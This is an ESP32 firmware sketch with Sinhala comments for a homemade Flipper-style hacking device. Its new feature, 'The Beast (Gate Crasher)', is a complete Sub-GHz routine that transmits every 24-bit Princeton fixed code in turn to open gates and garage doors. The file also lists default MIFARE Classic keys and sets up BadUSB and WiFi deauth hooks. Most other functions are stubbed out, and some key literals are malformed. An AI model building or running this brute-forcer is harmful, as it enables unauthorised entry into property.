/*
  DIY Flipper - "GOAT King" v20 - "The Beast" (Gate Crasher)
  - විස්තරය: Sub-GHz App එකට "Princeton (Fixed Code) Brute Forcer" add කිරීම.
    - මේක "Dumb Beast" (මෝඩ මෘගයෙක්).
    - "Great Responsibility" 5000% ක් අදාළයි!
*/

// --- 1. පුස්තකාල (Libraries) ---
#include <Wire.h>             // I2C
#include <U8g2lib.h>          // OLED Display
#include <SPI.h>              // SD Card & CC1101
#include <SD.h>               // SD Card
#include <IRremote.h>         // Infrared
#include <Adafruit_PN532.h>   // NFC
#include <RadioLib.h>         // Sub-GHz
#include <OneWire.h>          // iButton
#include <WiFi.h>             // WiFi
#include <BLEDevice.h>        // Bluetooth
#include "USB.h"              // BadUSB
#include "USBHIDKeyboard.h"   // BadUSB
#include "esp_wifi.h"         // Advanced WiFi
#include "esp_event.h"        // Advanced WiFi
#include <Preferences.h>      // Settings

// --- 2. Pin Map එක (වෙනසක් නෑ - ඔයාගේ standard module) ---
#define OLED_SCL 9
#define OLED_SDA 8
#define PN532_IRQ   17
#define PN532_RST   18
#define BTN_UP    1
#define BTN_DOWN  2
#define BTN_LEFT  3
#define BTN_RIGHT 4
#define BTN_OK    5
#define SPI_SCK   14
#define SPI_MISO  13
#define SPI_MOSI  12
#define SD_CS     10
#define CC1101_CS 11 
#define CC1101_GDO0 21
#define IR_RECV_PIN 7
#define IR_SEND_PIN 15
#define IBUTTON_PIN 6
#define VIBRA_MOTOR_PIN 16 

// --- 3. Global Settings ---
Preferences preferences; 
bool g_vibrationEnabled = true;

// --- 4. BadUSB Setup ---
USBHIDKeyboard keyboard;

// --- 5. Display ---
U8G2_SH1106_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, U8X8_PIN_NONE, OLED_SCL, OLED_SDA);

// --- 6. IR Setup ---
IRrecv IrReceiver(IR_RECV_PIN);
IRsend IrSender(IR_SEND_PIN);
#define RAW_BUFFER_LENGTH 750 

// --- 7. NFC Setup ---
Adafruit_PN532 nfc(PN532_IRQ, PN532_RST);
uint8_t mifareClassicKeys[][6] = {{0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF}, {0xA0, 0xB0, 0xC0, 0xD0, 0xE0, 0xF0}, {0xA1, 0B1, 0C1, 0xD1, 0xE1, 0xF1}, {0xB0, 0B1, 0B2, 0B3, 0B4, 0xB5}, {0x4D, 0x3A, 0x99, 0xC3, 51, 0xDD}, {0x1A, 0x98, 0x2C, 0x7E, 0x45, 0x9A}};
int numKeys = 6;

// --- 8. Sub-GHz Setup ---
CC1101 radio = new Module(CC1101_CS, CC1101_GDO0, RADIOLIB_NC, RADIOLIB_NC);
#define MAX_PULSES 1024
volatile unsigned long pulseDurations[MAX_PULSES];
volatile int pulseCount = 0;
volatile unsigned long lastTime = 0;
volatile bool capturing = false;
float currentSubGhzFreq = 433.92;
float frequenciesToScan[] = {315.0, 433.92, 868.0, 915.0};
int numFrequencies = 4;
unsigned long g_decodedData = 0; 
String g_decodedProto = "";

// --- 9. iButton Setup ---
OneWire ds(IBUTTON_PIN); 

// --- 10. WiFi Setup ---
String scannedNetworks[30];
int networkCount = 0;
uint8_t targetBSSID[6]; 
int targetChannel = 1;  
volatile bool g_deauthDetected = false; 

// --- 11. Bluetooth Setup ---
BLEScan* pBLEScan;
BLEAdvertising* pAdvertising; 
String scannedBTDevices[30]; 
int btDeviceCount = 0;
#define MAX_WHITELIST 20
#define MAX_SUSPECTS 30
String g_bleWhitelist[MAX_WHITELIST];
int g_whitelistCount = 0;
struct SuspectTracker { String id; int count; };
SuspectTracker g_suspects[MAX_SUSPECTS];
int g_suspectCount = 0;
volatile bool g_trackerDetected = false;

// --- (Callbacks & Classes v17 එකේ වගේමයි) ---
class TrackerDetectorCallbacks: public BLEAdvertisedDeviceCallbacks { /* ... v17 code ... */ };
class MyAdvertisedDeviceCallbacks: public BLEAdvertisedDeviceCallbacks { /* ... v17 code ... */ };

// --- 12. Main Menu ---
const char* mainMenu[] = {"Sub-GHz", "NFC", "Infrared", "iButton", "WiFi", "Bluetooth", "BadUSB", "GPIO", "Settings"};
int totalMenuItems = 9; 
int currentMenuItem = 0;

// --- 13. Vibration Function ---
void playVibration(int duration) {
  if (g_vibrationEnabled) {
    digitalWrite(VIBRA_MOTOR_PIN, HIGH);
    delay(duration);
    digitalWrite(VIBRA_MOTOR_PIN, LOW);
  }
}

// --- 14. SETUP ---
void setup() {
  Serial.begin(115200);
  Serial.println("\nDIY Flipper Booting (v20 - The Beast)"); // <-- Version වෙනස් කලා
  
  // (v19 එකේ setup code එකමයි, වෙනසක් නෑ)
  preferences.begin("diy-flipper", false);
  g_vibrationEnabled = preferences.getBool("vibration", true);
  pinMode(VIBRA_MOTOR_PIN, OUTPUT);
  digitalWrite(VIBRA_MOTOR_PIN, LOW);
  playVibration(200); 
  Wire.begin(OLED_SDA, OLED_SCL);
  u8g2.begin();
  u8g2.enableUTF8Print();
  drawBootScreen(); 
  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_LEFT, INPUT_PULLUP);
  pinMode(BTN_RIGHT, INPUT_PULLUP);
  pinMode(BTN_OK, INPUT_PULLUP);
  SPI.begin(SPI_SCK, SPI_MISO, SPI_MOSI);
  if (!SD.begin(SD_CS)) { u8g2.drawStr(0, 40, "SD Card Failed!"); u8g2.sendBuffer(); while (1); }
  u8g2.drawStr(0, 40, "SD Card OK!"); u8g2.sendBuffer();
  IrReceiver.begin(IR_RECV_PIN, ENABLE_LED_FEEDBACK);
  IrSender.begin();
  u8g2.drawStr(0, 50, "IR System OK!"); u8g2.sendBuffer();
  nfc.begin();
  if (nfc.getFirmwareVersion()) { u8g2.drawStr(0, 58, "NFC OK!"); nfc.SAMConfig(); }
  int state = radio.beginOOK(currentSubGhzFreq, 0.5, 5.0, 100.0, 0, 16); 
  if (state == RADIOLIB_ERR_NONE) { u8g2.drawStr(0, 64, "CC1101 SubGHz OK!"); }
  u8g2.sendBuffer();
  BLEDevice::init("DIY Flipper");
  pBLEScan = BLEDevice::getScan();
  pAdvertising = BLEDevice::getAdvertising(); 
  delay(1500); 
  drawMenu();
}

// --- 15. LOOP ---
void loop() {
  checkButtons();
}

// --- 16. Main Menu ---
void drawMenu() { /* ... v19 code ... */ }

// --- 17. Main Menu Buttons ---
void checkButtons() { /* ... v19 code ... */ }

// --- 18. Boot Screen & Temp Screen ---
void drawBootScreen() { /* ... v19 code ... */ }
void drawSelectedScreen(const char* selectedItem) { /* ... v19 code ... */ }


// -----------------------------------------------------------------
// ----------------- SUB-GHZ APP (The Beast) -----------------------
// -----------------------------------------------------------------

// --- Menu (වෙනස් කලා) ---
const char* subGhzMenu[] = {"Read Smart", "Read Raw", "Add Manually", "Princeton Brute-Force", "Freq Analyzer", "Saved Signals", "Back"};
int subGhzMenuIndex = 0;
int totalSubGhzMenuItems = 7; // 7ට වෙනස් කලා

void runSubGhzApp() {
  subGhzMenuIndex = 0; 
  drawSubGhzMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) {
      playVibration(40);
      subGhzMenuIndex = (subGhzMenuIndex + 1) % totalSubGhzMenuItems;
      drawSubGhzMenu(); 
      delay(200);
    }
    if (digitalRead(BTN_UP) == LOW) {
      playVibration(40);
      subGhzMenuIndex = (subGhzMenuIndex - 1 + totalSubGhzMenuItems) % totalSubGhzMenuItems;
      drawSubGhzMenu(); 
      delay(200);
    }
    if (digitalRead(BTN_OK) == LOW) { 
      playVibration(60);
      delay(200); 
      switch (subGhzMenuIndex) {
        case 0: runSubGhzReadSmart(); break; 
        case 1: runSubGhzReadRaw(true); break; 
        case 2: runSubGhzAddManually(); break; 
        case 3: runSubGhzBruteForce(); break; // <-- "The Beast"
        case 4: runSubGhzAnalyzer(); break;
        case 5: runSubGhzBrowse(); break;
        case 6: return;
      }
      drawSubGhzMenu(); 
    }
  }
}

// Menu (වෙනස් කලා)
void drawSubGhzMenu() {
  u8g2.clearBuffer(); 
  u8g2.setFont(u8g2_font_profont12_mf); 
  int y = 12; 
  String title = "--- Sub-GHz (" + String(currentSubGhzFreq) + "MHz) ---";
  u8g2.drawStr(0, y, title.c_str()); y += 14;
  for (int i = 0; i < totalSubGhzMenuItems; i++) { 
    if (i == subGhzMenuIndex) { 
      u8g2.drawRBox(0, y - 10, 128, 12, 2); 
      u8g2.setDrawColor(0); 
      u8g2.drawStr(4, y, subGhzMenu[i]); 
      u8g2.setDrawColor(1); 
    } else { 
      u8g2.drawStr(4, y, subGhzMenu[i]); 
    } 
    y += 9; // Spacing
  }
  u8g2.sendBuffer();
}

// Freq Analyzer (වෙනසක් නෑ)
void runSubGhzAnalyzer() { /* ... v19 code ... */ }
// Interrupt Handler (වෙනසක් නෑ)
void IRAM_ATTR subGhzPulseISR() { /* ... v19 code ... */ }
// Raw Read (වෙනසක් නෑ)
bool runSubGhzReadRaw(bool askSave) { /* ... v19 code ... */ }
// Wait for Save (වෙනසක් නෑ)
bool waitForSaveOrBack() { /* ... v19 code ... */ }
// Princeton Decoder (වෙනසක් නෑ)
bool decodePrinceton(unsigned long* pulses, int count) { /* ... v19 code ... */ }
// Princeton Encoder (වෙනසක් නෑ)
void transmitPrinceton(unsigned long data) { /* ... v19 code ... */ }
// Add Manually (වෙනසක් නෑ)
void runSubGhzAddManually() { /* ... v19 code ... */ }
// Smart Save (වෙනසක් නෑ)
void saveSubGhzSmart() { /* ... v19 code ... */ }
// Raw Save (වෙනසක් නෑ)
void saveSubGhzRaw() { /* ... v19 code ... */ }
// Browse (වෙනසක් නෑ)
void runSubGhzBrowse() { /* ... v19 code ... */ }
// Smart Transmit (වෙනසක් නෑ)
void transmitSubGhzSmart(String filename) { /* ... v19 code ... */ }
// Raw Replay (වෙනසක් නෑ)
void replaySubGhzRaw(String filename) { /* ... v19 code ... */ }
// Read Smart (වෙනසක් නෑ)
void runSubGhzReadSmart() { /* ... v19 code ... */ }


// -----------------------------------------------------------------
// ----------------- "The Beast" (අලුත්ම Code) --------------------
// -----------------------------------------------------------------

// "Brute Force" UI (Start Code එක select කරන්න)
unsigned long runSubGhzBruteForceConfig() {
  char hexData[7] = "000000"; 
  int cursor = 0; // 0-5

  while(true) {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_profont12_mf);
    u8g2.drawStr(0, 12, "Princeton Brute-Force");
    
    // Data Entry UI
    String dataStr = "Start: 0x";
    for(int i=0; i<6; i++) { dataStr += hexData[i]; }
    u8g2.drawStr(0, 30, dataStr.c_str());
    
    // Cursor
    u8g2.drawRBox(36 + (cursor * 6), 32, 7, 2, 1);
    
    u8g2.setFont(u8g2_font_profont10_mf);
    u8g2.drawStr(0, 48, "L/R=Move, U/D=Change");
    u8g2.drawStr(0, 60, "OK=START, Left=Back");
    u8g2.sendBuffer();

    // Button Check
    if (digitalRead(BTN_LEFT) == LOW) {
      playVibration(40);
      delay(200);
      if(cursor == 0) return 0xFFFFFFFF; // 0xFFFFFFFF = "Cancel"
      cursor = (cursor - 1 + 6) % 6;
    }
    if (digitalRead(BTN_RIGHT) == LOW) {
      playVibration(40);
      cursor = (cursor + 1) % 6;
      delay(200);
    }
    if (digitalRead(BTN_UP) == LOW) {
      playVibration(30);
      char c = hexData[cursor];
      if (c == '9') hexData[cursor] = 'A';
      else if (c == 'F') hexData[cursor] = '0';
      else hexData[cursor]++;
      delay(150);
    }
    if (digitalRead(BTN_DOWN) == LOW) {
      playVibration(30);
      char c = hexData[cursor];
      if (c == 'A') hexData[cursor] = '9';
      else if (c == '0') hexData[cursor] = 'F';
      else hexData[cursor]--;
      delay(150);
    }
    if (digitalRead(BTN_OK) == LOW) {
      playVibration(60);
      String fullHex = "0x" + String(hexData);
      return strtoul(fullHex.c_str(), NULL, 16);
    }
  }
}

// "The Beast" Main Function
void runSubGhzBruteForce() {
  // 1. Start Code එක user ගෙන් අහනවා
  unsigned long startCode = runSubGhzBruteForceConfig();
  
  if (startCode == 0xFFFFFFFF) return; // "Cancel" කලා

  // 2. Radio init (OOK)
  int state = radio.beginOOK(currentSubGhzFreq, 0.5, 5.0, 100.0, 0, 16);
  if (state != RADIOLIB_ERR_NONE) {
    u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Radio init failed!"); u8g2.sendBuffer(); delay(1500); return;
  }
  radio.transmitDirect();
  
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_profont12_mf);
  u8g2.drawStr(0, 15, "UNLEASHING BEAST!");
  u8g2.setFont(u8g2_font_profont10_mf); 
  u8g2.drawStr(0, 64, "Press Left to Stop"); 
  u8g2.sendBuffer();

  unsigned long currentCode = startCode;
  
  // 3. "The Beast" Loop
  while(true) {
    // "Stop" button එක check කරනවා
    if (digitalRead(BTN_LEFT) == LOW) { 
      playVibration(100); 
      radio.standby(); // Radio off
      delay(200); 
      return; // Menu එකට යනවා
    }

    // --- Princeton Transmit (v19 එකෙන්) ---
    // (අපි function call එකක් පාවිච්චි නොකර, speed එකට මෙතනම ලියනවා)
    noInterrupts(); // Timing critical
    
    // 1. Sync pulse
    radio.digitalWrite(HIGH); delayMicroseconds(350);
    radio.digitalWrite(LOW);  delayMicroseconds(10850); 
    
    // 2. 24-bit Data (currentCode)
    for (int i = 23; i >= 0; i--) {
      bool bit = (currentCode >> i) & 1;
      if (bit) { // "1" Bit
        radio.digitalWrite(HIGH); delayMicroseconds(1050);
        radio.digitalWrite(LOW);  delayMicroseconds(350);
      } else { // "0" Bit
        radio.digitalWrite(HIGH); delayMicroseconds(350);
        radio.digitalWrite(LOW);  delayMicroseconds(1050);
      }
    }
    radio.digitalWrite(LOW); // Low එකෙන් ඉවර කරනවා
    
    interrupts();
    // --- Transmit ඉවරයි ---

    // 4. Screen එක update කරනවා
    char hexData[10];
    sprintf(hexData, "Trying: 0x%06lX", currentCode & 0xFFFFFF);
    u8g2.setFont(u8g2_font_profont12_mf);
    u8g2.drawRBox(0, 29, 128, 12, 0); // Clear line
    u8g2.drawStr(0, 40, hexData);
    u8g2.sendBuffer();

    // 5. ඊළඟ code එක
    currentCode++;
    
    // 24-bit (0xFFFFFF) limit එක check කරනවා
    if (currentCode > 0xFFFFFF) {
      break; // ඉවරයි
    }
    
    delay(50); // පොඩි delay එකක් (Gate receiver එකට හුස්ම ගන්න)
  }
  
  radio.standby();
  
  u8g2.clearBuffer(); 
  u8g2.setFont(u8g2_font_profont12_mf); 
  u8g2.drawStr(0, 30, "Brute-Force Finished!"); 
  u8g2.sendBuffer();
  playVibration(300);
  delay(2000);
}


// -----------------------------------------------------------------
// ----------------- (අනිත් Apps ඔක්කොම මෙතන) -------------------
// -----------------------------------------------------------------
// (මෙතන ඔයාගේ පරණ v19 code එකේ Settings, GPIO, BadUSB,
// Bluetooth (Shield), WiFi (Shield), iButton (GOAT), NFC (GOAT) 
// සහ Infrared (GOAT) App code ඔක්කොම copy-paste කරන්න)
//
// (Code Redacted for Brevity -
//  Please copy-paste ALL functions from v19
//  into this space.)
// -----------------------------------------------------------------